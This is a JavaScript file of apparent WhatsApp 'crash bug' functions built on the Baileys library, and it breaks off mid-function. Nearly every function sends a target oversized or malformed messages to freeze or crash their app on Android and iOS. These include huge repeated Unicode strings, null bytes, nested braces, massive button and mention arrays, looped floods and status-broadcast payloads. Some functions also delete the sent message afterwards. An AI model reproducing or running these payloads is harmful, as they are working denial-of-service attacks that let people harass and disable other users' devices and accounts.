"use strict";
const { generateWAMessageFromContent, proto } = require("@whiskeysockets/baileys");
const crypto = require("crypto");
const fs     = require("fs");

function sleep(ms) { return new Promise(r => setTimeout(r, ms)); }

// ══════════════════════════════════════════
// BUG FUNCTIONS — ORIGINAL + SLEEP FIX
// ══════════════════════════════════════════

async function Delay(sock, target) {
  const id = "3EB0" + Date.now().toString(16).toUpperCase();
  const x  = { key: { remoteJid: target, fromMe: true, id, participant: target.endsWith("@g.us") ? sock.user?.id : undefined }, message: { extendedTextMessage: { text: "Ran New Era", contextInfo: { stanzaId: "QUOTED_" + Date.now().toString(16).toUpperCase(), participant: target, quotedMessage: { extendedTextMessage: { text: "kita lewati berdua", contextInfo: { stanzaId: "QUOTED2_" + Date.now().toString(16).toUpperCase(), participant: target, quotedMessage: { extendedTextMessage: { text: "RanModzz?¿" } } } } } } } } };
  await sock.relayMessage(x.key.remoteJid, x.message, { messageId: x.key.id });
  await sleep(800);
}

async function blankPACKING(sock, target) {
  await sock.relayMessage(target, {
    stickerPackMessage: {
      stickerPackId: "X",
      name: "./DICKYsad" + "؂ن؃؄ٽ؂ن؃".repeat(10000),
      publisher: "./dikiBukanDep" + "؂ن؃؄ٽ؂ن؃".repeat(10000),
      stickers: [
        { fileName: "FlMx-HjycYUqguf2rn67DhDY1X5ZIDMaxjTkqVafOt8=.webp", isAnimated: false, emojis: ["🀄"], accessibilityLabel: "woi", isLottie: true, mimetype: "application/pdf" },
        { fileName: "KuVCPTiEvFIeCLuxUTgWRHdH7EYWcweh+S4zsrT24ks=.webp", isAnimated: false, emojis: ["🀄"], accessibilityLabel: "pppp", isLottie: true, mimetype: "application/pdf" },
        { fileName: "wi+jDzUdQGV2tMwtLQBahUdH9U-sw7XR2kCkwGluFvI=.webp", isAnimated: false, emojis: ["🀄"], accessibilityLabel: "maklo", isLottie: true, mimetype: "application/pdf" },
        { fileName: "jytf9WDV2kDx6xfmDfDuT4cffDW37dKImeOH+ErKhwg=.webp", isAnimated: false, emojis: ["🀄"], accessibilityLabel: "pp", isLottie: true, mimetype: "application/pdf" },
        { fileName: "ItSCxOPKKgPIwHqbevA6rzNLzb2j6D3-hhjGLBeYYc4=.webp", isAnimated: false, emojis: ["🀄"], accessibilityLabel: "ppp", isLottie: true, mimetype: "application/pdf" },
        { fileName: "1EFmHJcqbqLwzwafnUVaMElScurcDiRZGNNugENvaVc=.webp", isAnimated: false, emojis: ["🀄"], accessibilityLabel: "ppp", isLottie: true, mimetype: "application/pdf" },
        { fileName: "3UCz1GGWlO0r9YRU0d-xR9P39fyqSepkO+uEL5SIfyE=.webp", isAnimated: false, emojis: ["🀄"], accessibilityLabel: "pppp", isLottie: true, mimetype: "application/pdf" },
        { fileName: "1cOf+Ix7+SG0CO6KPBbBLG0LSm+imCQIbXhxSOYleug=.webp", isAnimated: false, emojis: ["🀄"], accessibilityLabel: "ppp", isLottie: true, mimetype: "application/pdf" },
        { fileName: "5R74MM0zym77pgodHwhMgAcZRWw8s5nsyhuISaTlb34=.webp", isAnimated: false, emojis: ["🀄"], accessibilityLabel: "pppp", isLottie: true, mimetype: "application/pdf" },
        { fileName: "3c2l1jjiGLMHtoVeCg048To13QSX49axxzONbo+wo9k=.webp", isAnimated: false, emojis: ["🀄"], accessibilityLabel: "pppp", isLottie: true, mimetype: "application/pdf" }
      ],
      fileLength: "999999", fileSha256: "4HrZL3oZ4aeQlBwN9oNxiJprYepIKT7NBpYvnsKdD2s=", fileEncSha256: "1ZRiTM82lG+D768YT6gG3bsQCiSoGM8BQo7sHXuXT2k=", mediaKey: "X9cUIsOIjj3QivYhEpq4t4Rdhd8EfD5wGoy9TNkk6Nk=",
      directPath: "/v/t62.15575-24/24265020_2042257569614740_7973261755064980747_n.enc?ccb=11-4&oh=01_Q5AaIJUsG86dh1hY3MGntd-PHKhgMr7mFT5j4rOVAAMPyaMk&oe=67EF584B&_nc_sid=5e03e0",
      contextInfo: { quotedMessage: { paymentInviteMessage: { serviceType: 3, expiryTimestamp: Date.now() + 1814400000 }, forwardedAiBotMessageInfo: { botName: "META AI", botJid: Math.floor(Math.random() * 5000000) + "@s.whatsapp.net", creatorName: "Bot" } } },
      packDescription: "./diki" + "؂ن؃؄ٽ؂ن؃".repeat(10000), mediaKeyTimestamp: "1741150286",
      trayIconFileName: "2496ad84-4561-43ca-949e-f644f9ff8bb9.png",
      thumbnailDirectPath: "/v/t62.15575-24/11915026_616501337873956_5353655441955413735_n.enc?ccb=11-4&oh=01_Q5AaIB8lN_sPnKuR7dMPKVEiNRiozSYF7mqzdumTOdLGgBzK&oe=67EF38ED&_nc_sid=5e03e0",
      thumbnailSha256: "R6igHHOD7+oEoXfNXT+5i79ugSRoyiGMI/h8zxH/vcU=", thumbnailEncSha256: "xEzAq/JvY6S6q02QECdxOAzTkYmcmIBdHTnJbp3hsF8=", thumbnailHeight: 252, thumbnailWidth: 252,
      imageDataHash: "ODBkYWY0NjE1NmVlMTY5ODNjMTdlOGE3NTlkNWFkYTRkNTVmNWY0ZThjMTQwNmIyYmI1ZDUyZGYwNGFjZWU4ZQ==", stickerPackSize: "999999999", stickerPackOrigin: "1"
    }
  }, { participant: { jid: target } });
  await sleep(800);
}

async function BlankChatnoctra(sock, target) {
  const mbg = { newsletterAdminInviteMessage: { newsletterJid: "1234523456789@newsletter", inviteCode: "𑜦𑜠".repeat(250000), inviteExpiration: 99999999999, newsletterName: "ោ៝" + "ꦾ".repeat(250000) }, body: { text: "- # GXC ん.? " + "ោ៝".repeat(25000) + "ꦾ".repeat(25000) + "@5".repeat(50000) }, nativeFlowMessage: { messageParamJson: "{".repeat(25000) }, buttons: [{ name: "cta_url", buttonParamJson: "\u0000".repeat(25000) }] };
  await sock.relayMessage(target, mbg, { participant: { jid: target }, messageId: null });
  await sleep(600);
}

async function XST44(sock, target) {
  const Blank44 = { groupInviteMessage: { groupJid: "1@g.us", inviteCode: "ꦽ".repeat(1000), inviteExpiration: "99999999999", groupName: "- # GXC ん.? " + "ꦾ".repeat(2500), caption: "- # GXC ん.? " + "ꦾ".repeat(2000), body: { text: "𑇂𑆵𑆴𑆿" + "ោ៝".repeat(2500) + "ꦾ".repeat(25000) + "ꦽ".repeat(5000) } }, contextInfo: { pairedMediaType: "NOT_PAIRED_MEDIA", isQuestion: true, isGroupStatus: true, forwardingScore: 9741, isForwarded: true } };
  await sock.relayMessage(target, Blank44, { participant: { jid: target } });
  await sleep(600);
}

async function nativeFrz(sock, target) {
  await sock.relayMessage(target, { viewOnceMessage: { message: { interactiveMessage: { body: { text: "- # GXC ん.? " + "ꦽ".repeat(5000) }, nativeFlowMessage: { messageParamsJson: "{".repeat(10000), buttons: Array.from({ length: 500000 }, () => ({})) }, contextInfo: { mentionedJid: [target] } } } } }, { participant: { jid: target } });
  await sleep(800);
}

async function RaP(sock, target) {
  await sock.relayMessage(target, { message: { interactiveMessage: { body: { text: "\0" }, nativeFlowMessage: { name: "review_and_pay", buttonParamsJson: `{"reference_id":"${"𑇂".repeat(50000)}","currency":"IDR","total_amount":{"value":150000,"offset":100},"order":{"status":"pending","subtotal":{"value":120000,"offset":100},"tax":{"value":30000,"offset":100},"items":[{"name":"${"\0".repeat(9000)}","amount":{"value":12000000,"offset":100},"quantity":1000}]}}` } } } }, { participant: { jid: target } });
  await sleep(600);
}

async function CrashLockScreen(sock, target) {
  const mentionedJid = ["0@s.whatsapp.net", ...Array.from({ length: 2000 }, () => "1" + Math.floor(Math.random() * 5000000) + "@s.whatsapp.net")];
  const msg1 = await generateWAMessageFromContent(target, { viewOnceMessage: { message: { interactiveMessage: { body: { text: "- # GXC ん.? " + "ោ៝".repeat(25000) + "ꦾ".repeat(25000) + "@5".repeat(50000) }, contextInfo: { mentionedJid, stanzaId: "123", quotedMessage: { paymentInviteMessage: { serviceType: 3, expiryTimestamp: Date.now() + 1814400000 }, forwardedAiBotMessageInfo: { botName: "META AI", botJid: Math.floor(Math.random() * 5000000) + "@s.whatsapp.net", creatorName: "Bot" } } }, nativeFlowMessage: { messageParamsJson: "{".repeat(10000), buttons: [{ name: "single_select", buttonParamJson: "" }, { name: "call_permission_request", buttonParamJson: JSON.stringify({ status: true }) }, { name: "mpm", buttonParamJson: JSON.stringify({ status: true }) }] } } } } }, {});
  const msg2 = generateWAMessageFromContent(target, { viewOnceMessageV2: { message: { listResponseMessage: { title: "- # GXC ん.? " + "ꦾ".repeat(5000), listType: 4, buttonText: { displayText: "🩸" }, sections: [], singleSelectReply: { selectedRowId: "⌜⌟" }, contextInfo: { participant: target, mentionedJid: ["0@s.whatsapp.net", ...Array.from({ length: 1900 }, () => "1" + Math.floor(Math.random() * 5000000) + "@s.whatsapp.net")], remoteJid: "GXC", quotedMessage: { paymentInviteMessage: { serviceType: 1, expiryTimestamp: Math.floor(Date.now() / 1000) + 60 } }, externalAdReply: { title: "☀️", body: "🩸", mediaType: 1, renderLargerThumbnail: false, nativeFlowButtons: [{ name: "payment_info", buttonParamsJson: "" }, { name: "call_permission_request", buttonParamsJson: "" }] }, extendedTextMessage: { text: "ꦾ".repeat(20000) + "@1".repeat(20000), contextInfo: { stanzaId: target, participant: target, quotedMessage: { conversation: "GXC" + "ꦾ࣯࣯".repeat(50000) + "@1".repeat(20000) }, disappearingMode: { initiator: "CHANGED_IN_CHAT", trigger: "CHAT_SETTING" } }, inviteLinkGroupTypeV2: "DEFAULT" }, participant: target } } } } }, {});
  const msg3 = await generateWAMessageFromContent(target, { viewOnceMessage: { message: { interactiveMessage: { header: { title: "ꦾ࣯࣯".repeat(50000), locationMessage: { degreesLatitude: 0, degreesLongitude: 0 }, hasMediaAttachment: true }, body: { text: "GXC" + "ោ៝".repeat(25000) + "ꦾ".repeat(25000) + "@5".repeat(50000) }, nativeFlowMessage: { messageParamJson: "{[".repeat(50000), buttons: [{ name: "cta_call", buttonParamsJson: JSON.stringify({ status: true }) }, { name: "cta_copy", buttonParamsJson: JSON.stringify({ display_text: "ꦽ".repeat(50000) }) }, { name: "quick_reply", buttonParamsJson: JSON.stringify({ display_text: "ꦽ".repeat(50000) }) }] } } } } }, {});
  await sock.relayMessage(target, msg1.message, { messageId: msg1.key.id, participant: { jid: target } }); await sleep(400);
  await sock.relayMessage(target, msg2.message, { messageId: msg2.key.id, participant: { jid: target } }); await sleep(400);
  await sock.relayMessage(target, msg3.message, { messageId: msg3.key.id, participant: { jid: target } }); await sleep(600);
}

async function kontolbapalu(sock, target) {
  sock.relayMessage(target, { viewOnceMessage: { message: { interactiveMessage: { body: { text: "\u0007" }, nativeFlowMessage: { messageParamsJson: JSON.stringify({ name: "call_pemission_request", title: "#gxc", header: "- # GXC ん.? ", body: "explanation" }), buttons: [{ name: "single_select", buttonParamsJson: `{"title":"- # GXC ん.? ${"᬴".repeat(100000)}","sections":[{"title":"GXC","rows":[]}]}` }, { name: "single_select", buttonParamsJson: `{"title":"- # GXC ん.? ${"᬴".repeat(100000)}","sections":[{"title":"GXC","rows":[]}]}` }, { name: "single_select", buttonParamsJson: `{"title":"- # GXC ん.? ${"᬴".repeat(100000)}","sections":[{"title":"GXC","rows":[]}]}` }] } } } } }, {});
  await sleep(600);
}

async function LocatonStc(sock, target) {
  const payload = "᬴᬴᬴".repeat(15000) + "꧔꧈".repeat(15000) + "ꦽ".repeat(20000);
  const message = { viewOnceMessage: { message: { ephemeralMessage: { message: { interactiveMessage: { header: { title: payload, hasMediaAttachment: false, locationMessage: { degreesLatitude: 992.999999, degreesLongitude: -932.8889989, name: payload, address: payload } }, body: { text: "- # GXC ん.? " + "꧔꧈".repeat(2000) }, contextInfo: { participant: target, mentionedJid: ["0@s.whatsapp.net", ...Array.from({ length: 1900 }, () => "1" + Math.floor(Math.random() * 5000000) + "@s.whatsapp.net")], remoteJid: "X", stanzaId: "123", nativeFlowMessage: { messageParamJson: "{".repeat(25000) }, stickerMessage: { url: "https://mmg.whatsapp.net/o1/v/t62.7118-24/f2/m231/AQPldM8QgftuVmzgwKt77-USZehQJ8_zFGeVTWru4oWl6SGKMCS5uJb3vejKB-KHIapQUxHX9KnejBum47pJSyB-htweyQdZ1sJYGwEkJw?ccb=9-4&oh=01_Q5AaIRPQbEyGwVipmmuwl-69gr_iCDx0MudmsmZLxfG-ouRi&oe=681835F6&_nc_sid=e6ed6c&mms3=true", fileSha256: "mtc9ZjQDjIBETj76yZe6ZdsS6fGYL+5L7a/SS6YjJGs=", fileEncSha256: "tvK/hsfLhjWW7T6BkBJZKbNLlKGjxy6M6tIZJaUTXo8=", mediaKey: "ml2maI4gu55xBZrd1RfkVYZbL424l0WPeXWtQ/cYrLc=", mimetype: "image/webp", height: 9999, width: 9999, directPath: "/o1/v/t62.7118-24/f2/m231/AQPldM8QgftuVmzgwKt77-USZehQJ8_zFGeVTWru4oWl6SGKMCS5uJb3vejKB-KHIapQUxHX9KnejBum47pJSyB-htweyQdZ1sJYGwEkJw", fileLength: 12260, mediaKeyTimestamp: "1743832131", isAnimated: false, isAvatar: false, isAiSticker: false, isLottie: false } } } } } } } };
  await sock.relayMessage(target, message, { participant: { jid: target } });
  await sleep(800);
}

async function FreezeHard(sock, target) {
  const msg1 = { viewOnceMessage: { message: { interactiveResponseMessage: { body: { text: "- # GXC ん.? " }, nativeFlowResponseMessage: { name: "single_select", paramsJson: "\x10".repeat(1030000), version: 3 } } } } };
  const msg2 = { viewOnceMessage: { message: { interactiveMessage: { header: { hasMediaAttachment: true, locationMessage: { jpegThumbnail: "/9j/4AAQSkZJRgABAQAAAQABAAD/2wCEABsbGxscGx4hIR4qLSgtKj04MzM4PV1CR0JHQl2NWGdYWGdYjX2Xe3N7l33gsJycsOD/2c7Z//////////////8BGxsbGxwbHiEhHiotKC0qPTgzMzg9XUJCR0JHQl1hjX2Xe3N7l33gsJycsOD/2c7Z////////////////CABEIAEgASAMBIgACEQEDEQH/xAAvAAACAwEBAAAAAAAAAAAAAAAABQEDBAIGAQEBAQEAAAAAAAAAAAAAAAAAAQID/9oADAMBAAIQAxAAAADzk9SclkpPXF+5iiyM2sklt0VsUww2IzVexT7ebhvSik1Cm1Q0G7HLrxdFdlQuxdrSswHScPkF2L6S5Cyj0uLSvEKrZkOTorkAnQB6pYAk4AgA/8QAJRAAAgICAgICAQUAAAAAAAAAAQIAAwQREgEQMQUTFCAiMlJx/9oACAEBAAE/AJqcZ3EcejHRdcoTBD41AJxgWEbXUZdHqDUPhKS46ENbIex4pwb7ByCyypqyVYaM46acDCpEC7mMCQVE466ddyrC3YP6ytQiAAT5KlmsUqs/DIBLGPRpSRHXYinqYj8WMRlaVqEUdQeo4B9y019ncu4rUW37nUVyJgIb7fRAiJRT/HtpU2/fh9aOzqXWYwJBtmfYnFVRtiLYy+MLJUp9ajUDHcwbftyLSD0PGQdKZ8giaVx0TCfNVprIIlucXTSjU+FfQeFplHoiZT83/wA/VRfZSf2mU5aGlSXmZkr3poTD4//EABwRAAICAgMAAAAAAAAAAAAAAAEQABAgIQISQf/aAAgBAgEBPwBDYfhXEzUIlisOzOJf/8QAGREAAgMBAAAAAAAAAAAAAAAAAREAECAw/9oACAEDAQE/ANkU4sLn/9k=", degreesLatitude: 0, degreesLongitude: 0 } }, body: { text: "\u0000".repeat(10000) }, footer: { text: "- # GXC ん.? " }, nativeFlowMessage: { messageParamsJson: "{".repeat(10000), buttons: [{ name: "single_select", buttonParamsJson: `{"title":"\0${"\u0018".repeat(1000)}","sections":[{"title":"GXC","rows":[]}]}` }, { name: "galaxy_message", buttonParamsJson: "\u0000".repeat(10000) }] } } } } };
  const msg3 = { viewOnceMessage: { message: { interactiveMessage: { body: { text: "- # GXC ん.? " + "ん.".repeat(5000) }, nativeFlowMessage: { messageParamsJson: "{".repeat(10000), buttons: Array.from({ length: 500000 }, () => ({})) } } } } };
  for (let i = 0; i < 75; i++) {
    await new Promise(r => setTimeout(r, 200));
    await sock.relayMessage(target, msg1, { messageId: null }).catch(() => {}); await sleep(300);
    await sock.relayMessage(target, msg2, { messageId: null }).catch(() => {}); await sleep(300);
    await sock.relayMessage(target, msg3, { messageId: null }).catch(() => {}); await sleep(500);
  }
}

async function locxX(sock, target) {
  const msg = generateWAMessageFromContent(target, { buttonsMessage: { locationMessage: { degreesLongitude: 0, degreesLatitude: 0, jpegThumbnail: "", name: "- # GXC ん.? ", url: "https://t.me/GenosDev" }, contentText: "\0", contextInfo: { mentionedJid: [target] }, buttons: [{ buttonId: "\0", buttonText: { displayText: "ี".repeat(300000) }, type: 1 }], headerType: 6 } }, {});
  await sock.relayMessage(target, msg.message, {}); await sleep(500);
  await sock.chatModify({ delete: true, lastMessages: [{ key: { remoteJid: target, fromMe: true, id: msg.key.id }, messageTimestamp: Date.now() }] }, target); await sleep(300);
}

async function GlxButton(sock, target) {
  const msg = await generateWAMessageFromContent(target, { message: { buttonsMessage: { contentText: "- # GXC ん.? ", buttons: [{ buttonId: "x", buttonText: { displayText: "\x10" }, type: 2, nativeFlowInfo: { name: "galaxy_message", paramsJson: "\0" } }] } } }, {});
  await sock.relayMessage(target, msg.message, { messageId: msg.key.id }); await sleep(1000);
  await sock.chatModify({ clear: { messages: [{ id: msg.key.id, fromMe: msg.key.fromMe, timestamp: msg.messageTimestamp?.low || Date.now() }] } }, target); await sleep(500);
}

async function crashuix(sock, target) {
  let msgId = await sock.relayMessage(target, { viewOnceMessage: { message: { extendedTextMessage: { text: "ꦾ".repeat(60000), contextInfo: { mentionedJid: [target] } } } } }, { participant: { jid: target } });
  await sleep(500);
  const idmsg = { remoteJid: target, fromMe: true, id: msgId };
  for (let i = 0; i < 999; i++) { await sock.relayMessage(target, { statusQuestionAnswerMessage: { key: idmsg, text: "- # GXC ん.? " } }, { participant: { jid: target } }).catch(() => {}); if (i % 50 === 0) await sleep(300); }
  await sleep(500);
}

async function BlankFreeze(sock, target) {
  await sock.relayMessage(target, { interactiveMessage: { body: { text: "- # GXC ん.? " }, nativeFlowMessage: { buttons: [{ name: "review_and_pay", buttonParamsJson: JSON.stringify({ currency: "IDR", total_amount: { value: 999999999999, offset: 100 }, reference_id: "\u0000".repeat(5000), order: { status: "pending", items: [{ name: "𑇂𑆵𑆴𑆿".repeat(9999), amount: { value: 100000, offset: 100 }, quantity: 99999 }] } }) }] } } }, { participant: { jid: target } }); await sleep(500);
  await sock.relayMessage(target, { stickerPackMessage: { stickerPackId: "bcdf1b38-4ea9-4f3e-b6db-e428e4a581e5", name: "z".repeat(100000), publisher: "x".repeat(80000), stickers: [], fileLength: "9999999999999", fileSha256: "G5M3Ag3QK5o2zw6nNL6BNDZaIybdkAEGAaDZCWfImmI=", fileEncSha256: "2KmPop/J2Ch7AQpN6xtWZo49W5tFy/43lmSwfe/s10M=", mediaKey: "rdciH1jBJa8VIAegaZU2EDL/wsW8nwswZhFfQoiauU0=", directPath: "/v/t62.15575-24/11927324_562719303550861_518312665147003346_n.enc", packDescription: "y".repeat(70000), stickerPackOrigin: "USER_CREATED" } }, {}); await sleep(500);
  await sock.relayMessage(target, { interactiveMessage: { nativeFlowMessage: { buttons: [{ name: "payment_info", buttonParamsJson: JSON.stringify({ currency: "IDR", total_amount: { value: 0, offset: 100 }, reference_id: Date.now().toString(), type: "physical-goods", order: { status: "pending", subtotal: { value: 0, offset: 100 }, order_type: "ORDER", items: [{ name: "𑇂𑆵𑆴𑆿".repeat(90000), amount: { value: 0, offset: 100 }, quantity: 0 }] }, payment_settings: [{ type: "pix_static_code", pix_static_code: { merchant_name: "GXC", key: "\u0000".repeat(900000), key_type: "CPF" } }] }) }] } } }, { participant: { jid: target } }); await sleep(600);
}

async function iosQsx(sock, target) {
  let msg = generateWAMessageFromContent(target, { contactMessage: { displayName: "🦠⃰ GXC Superior" + "𑇂𑆵𑆴𑆿".repeat(10000), vcard: `BEGIN:VCARD\nVERSION:3.0\nN:;🦠⃰ GXC Superior${"𑇂𑆵𑆴𑆿".repeat(10000)};;;\nFN:GXC${"𑇂𑆵𑆴𑆿".repeat(10000)}\nNICKNAME:GXC${"ᩫᩫ".repeat(4000)}\nORG:GXC${"ᩫᩫ".repeat(4000)}\nTITLE:GXC${"ᩫᩫ".repeat(4000)}\nitem1.TEL;waid=6287873499996:+62 878-7349-9996\nitem1.X-ABLabel:Telepon\nEND:VCARD`, contextInfo: { participant: target, externalAdReply: { automatedGreetingMessageShown: true, automatedGreetingMessageCtaType: "\u0000".repeat(100000), greetingMessageBody: "\u0000" } } } }, {});
  await sock.relayMessage("status@broadcast", msg.message, { messageId: msg.key.id, statusJidList: [target], additionalNodes: [{ tag: "meta", attrs: {}, content: [{ tag: "mentioned_users", attrs: {}, content: [{ tag: "to", attrs: { jid: target }, content: undefined }] }] }] });
  await sleep(1000);
}

async function ExIOS(sock, target) {
  await sock.relayMessage("status@broadcast", { extendedTextMessage: { text: "- # GXC ん.? " + "𑇂𑆵𑆴𑆿".repeat(40000), matchedText: "https://t.me/GenosDev", jpegThumbnail: null, previewType: 6, contextInfo: { mentionedJid: Array.from({ length: 512 }, (_, n) => `628${n + 725}@s.whatsapp.net`), isForwarded: true, forwardedNewsletterMessageInfo: { newsletterJid: "2111@newsletter", newsletterName: "GXC", serverMessageId: 7205 } } } }, { statusJidList: [target], additionalNodes: [{ tag: "meta", attrs: { status_setting: "contacts" }, content: [{ tag: "mentioned_users", attrs: {}, content: [{ tag: "to", attrs: { jid: target }, content: [] }] }] }] });
  await sleep(1000);
}

async function PahinaApple(sock, jid) {
  const msg = generateWAMessageFromContent(jid, { locationMessage: { name: "- # GXC ん.? " + "𑇂𑆵𑆴𑆿𑆿".repeat(15000), address: "𑇂𑆵𑆴𑆿𑆿".repeat(15000) } }, {});
  await sock.relayMessage("status@broadcast", msg.message, { messageId: msg.key.id, statusJidList: [jid], additionalNodes: [{ tag: "meta", attrs: {}, content: [{ tag: "mentioned_users", attrs: {}, content: [{ tag: "to", attrs: { jid }, content: undefined }] }] }] });
  await sleep(1000);
}

async function IphoneCrash(sock, target) {
  try {
    const locationMessage = { degreesLatitude: -9.09999262999, degreesLongitude: 199.99963118999, jpegThumbnail: null, name: "- # GXC ん.? " + "𑇂𑆵𑆴𑆿".repeat(15000), address: "- # GXC ん.? " + "𑇂𑆵𑆴𑆿".repeat(5000), url: `https://${"𑇂𑆵𑆴𑆿".repeat(25000)}.com` };
    const msg  = await generateWAMessageFromContent(target, { viewOnceMessage: { message: { locationMessage } } }, {});
    const extendedTextMessage = { text: "- # GXC ん.? ", matchedText: "https://t.me/GenosDev", description: "- # GXC ん.? " + "𑇂𑆵𑆴𑆿".repeat(15000), title: "- # GXC ん.? " + "𑇂𑆵𑆴𑆿".repeat(15000), previewType: "NONE", thumbnailDirectPath: "/v/t62.36144-24/32403911_656678750102553_6150409332574546408_n.enc?ccb=11-4&oh=01_Q5AaIZ5mABGgkve1IJaScUxgnPgpztIPf_qlibndhhtKEs9O&oe=680D191A&_nc_sid=5e03e0", thumbnailSha256: "eJRYfczQlgc12Y6LJVXtlABSDnnbWHdavdShAWWsrow=", thumbnailEncSha256: "pEnNHAqATnqlPAKQOs39bEUXWYO+b9LgFF+aAF0Yf8k=", mediaKey: "8yjj0AMiR6+h9+JUSA/EHuzdDTakxqHuSNRmTdjGRYk=", mediaKeyTimestamp: "1743101489", thumbnailHeight: 641, thumbnailWidth: 640, inviteLinkGroupTypeV2: "DEFAULT" };
    const msg2 = await generateWAMessageFromContent(target, { viewOnceMessage: { message: { extendedTextMessage } } }, {});
    await sock.relayMessage("status@broadcast", msg.message, { messageId: msg.key.id, statusJidList: [target], additionalNodes: [{ tag: "meta", attrs: {}, content: [{ tag: "mentioned_users", attrs: {}, content: [{ tag: "to", attrs: { jid: target }, content: undefined }] }] }] }); await sleep(800);
    await sock.relayMessage("status@broadcast", msg2.message, { messageId: msg2.key.id, statusJidList: [target], additionalNodes: [{ tag: "meta", attrs: {}, content: [{ tag: "mentioned_users", attrs: {}, content: [{ tag: "to", attrs: { jid: target }, content: undefined }] }] }] }); await sleep(800);
  } catch (e) { console.error(e); }
}

async function freezeios(sock, target) {
  await sock.relayMessage(target, { requestPhoneNumberMessage: { contextInfo: { externalAdReply: { title: "- # GXC ん.? ", body: "𑇂𑆵𑆴𑆿".repeat(30000), mediaType: 1, sourceUrl: "https://t.me/GenosDev", thumbnailUrl: "https://t.me/GenosDev", renderLargerThumbnail: true, showAdAttribution: false }, forwardedNewsletterMessageInfo: { newsletterJid: "120363420757607688@newsletter", newsletterName: "𑇂𑆵𑆴𑆿".repeat(30000), serverMessageId: 7205 } } } }, { participant: { jid: target } });
  await sleep(800);
}

async function iosCtt(sock, target) {
  await sock.relayMessage(target, { contactMessage: { displayName: "- # GXC ん.? " + "𑇂𑆵𑆴𑆿".repeat(10000), vcard: `BEGIN:VCARD\nVERSION:3.0\nN:;GXC${"𑇂𑆵𑆴𑆿".repeat(10000)};;;\nFN:GXC${"𑇂𑆵𑆴𑆿".repeat(10000)}\nNICKNAME:GXC${"ᩫᩫ".repeat(4000)}\nORG:GXC${"ᩫᩫ".repeat(4000)}\nTITLE:GXC${"ᩫᩫ".repeat(4000)}\nitem1.TEL;waid=6287873499996:+62 878-7349-9996\nitem1.X-ABLabel:Telepon\nEND:VCARD`, contextInfo: { externalAdReply: { automatedGreetingMessageShown: true, automatedGreetingMessageCtaType: "\u0000".repeat(100000), greetingMessageBody: "- # GXC ん.? " } } } }, { participant: true });
  await sleep(800);
}

async function blankIosNewest(sock, target) {
  const botTag = Array.from({ length: 20900 }, (_, p) => `8670513176${p}@bot`);
  const yy = `BEGIN:VCARD\nVERSION:3.0\nN:;GXC;;;\nFN:GXC\nORG:GXC\nTEL;type=CELL;type=VOICE;waid=5512997641074:+55 12 99764-1074\nEND:VCARD`;
  for (let i = 0; i < 5; i++) {
    const msg = await generateWAMessageFromContent(target, { viewOnceMessage: { message: { contactsArrayMessage: { displayName: "X", contacts: Array.from({ length: 17 }, () => ({ displayName: "\u0000".repeat(10000), vcard: yy })), contextInfo: { botMessageSharingInfo: { forwardScore: 9999 }, forwardedAiBotMessageInfo: { botName: "- # GXC ん.? ", botJid: botTag, creatorName: "- # GXC ん.? " }, externalAdReply: { automatedGreetingMessageShown: true, automatedGreetingMessageCtaType: "\u0000".repeat(100000), greetingMessageBody: "- # GXC ん.? " } } } } } }, { participant: { jid: target } });
    await sock.relayMessage(target, msg.message, {}); await sleep(600);
  }
}

async function StuckLogo(sock, target) {
  await sock.relayMessage(target, { viewOnceMessage: { message: { interactiveMessage: { header: { locationMessage: { degressLatitude: -0, degressLongitude: 2 } }, body: { title: "- # GXC ん.? ", hasMediaAttachment: true }, nativeFlowMessage: { messageParamsJson: "{[".repeat(5000), buttons: [{ name: "catalog_message", buttonParamsJson: JSON.stringify({ note: "GXC" }) }, { name: "send_location", buttonParamsJson: JSON.stringify({ note: "GXC" }) }, { name: "galaxy_message", buttonParamsJson: JSON.stringify({ note: "GXC" }) }] }, messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 } } } } }, { messageId: null, participant: { jid: target } }); await sleep(400);
  await sock.relayMessage(target, { newsletterAdminInviteMessage: { newsletterJid: "120363321780343299@newsletter", newsletterName: "ꦾ".repeat(45000), caption: "ꦽ".repeat(250000), inviteExpiration: "909092899" } }, { messageId: null, participant: { jid: target } }); await sleep(400);
  await sock.relayMessage(target, { groupInviteMessage: { groupJid: "1@g.us", inviteCode: "ꦽ".repeat(29000), inviteExpiration: "99999999999", groupName: "- # GXC ん.? " + "ꦾ".repeat(38000), caption: "- # GXC ん.? " + "ꦾ".repeat(35000), body: { text: "\u200B" + "ោ៝".repeat(2500) + "ꦾ".repeat(25000) + "ꦽ".repeat(5000) } } }, { messageId: null, participant: { jid: target } }); await sleep(600);
}

async function Delayultimate(sock, target) {
  try {
    const s = { groupStatusMessageV2: { message: { interactiveMessage: { body: { text: "GXC" }, nativeFlowMessage: { buttons: "\u001A".repeat(500000) } } } } };
    await sock.relayMessage(target, s, {}); await sleep(500);
    const u = { groupStatusMessageV2: { message: { interactiveMessage: { body: { text: " " }, nativeFlowMessage: { buttons: "\u0000".repeat(500000) } } } } };
    await sock.relayMessage(target, u, {}); await sleep(500);
    await sock.relayMessage(target, { groupStatusMessageV2: { message: { interactiveResponseMessage: { body: { text: "\u0000".repeat(200000), title: "\u0000".repeat(200000), format: "DEFAULT" }, nativeFlowResponseMessage: { name: "call_permission_request", paramsJson: "\u0000".repeat(500000), version: 3 } } } } }, { participant: { jid: target } }); await sleep(500);
    const k = { interactiveMessage: { body: { text: "GXC" }, nativeFlowMessage: { buttons: Array.from({ length: 500000 }, () => ({})) } } };
    await sock.relayMessage(target, k, {}); await sleep(600);
  } catch (err) { console.error("Delayultimate error:", err); }
}

async function BulldozerQuota(sock, target) {
  const msg = generateWAMessageFromContent(target, { viewOnceMessage: { message: { interactiveMessage: { body: { text: "\u0000" }, nativeFlowMessage: { messageParamsJson: "{}".repeat(10000) }, contextInfo: { remoteJid: "status@broadcast", mentionedJid: Array.from({ length: 42000 }, () => `1${Math.floor(Math.random() * 500000)}@s.whatsapp.net`) } } } } }, {});
  await sock.relayMessage(target, msg.message, { participant: true, messageId: msg.key.id }); await sleep(1000);
}

async function BulldozerQuotaV2(sock, target) {
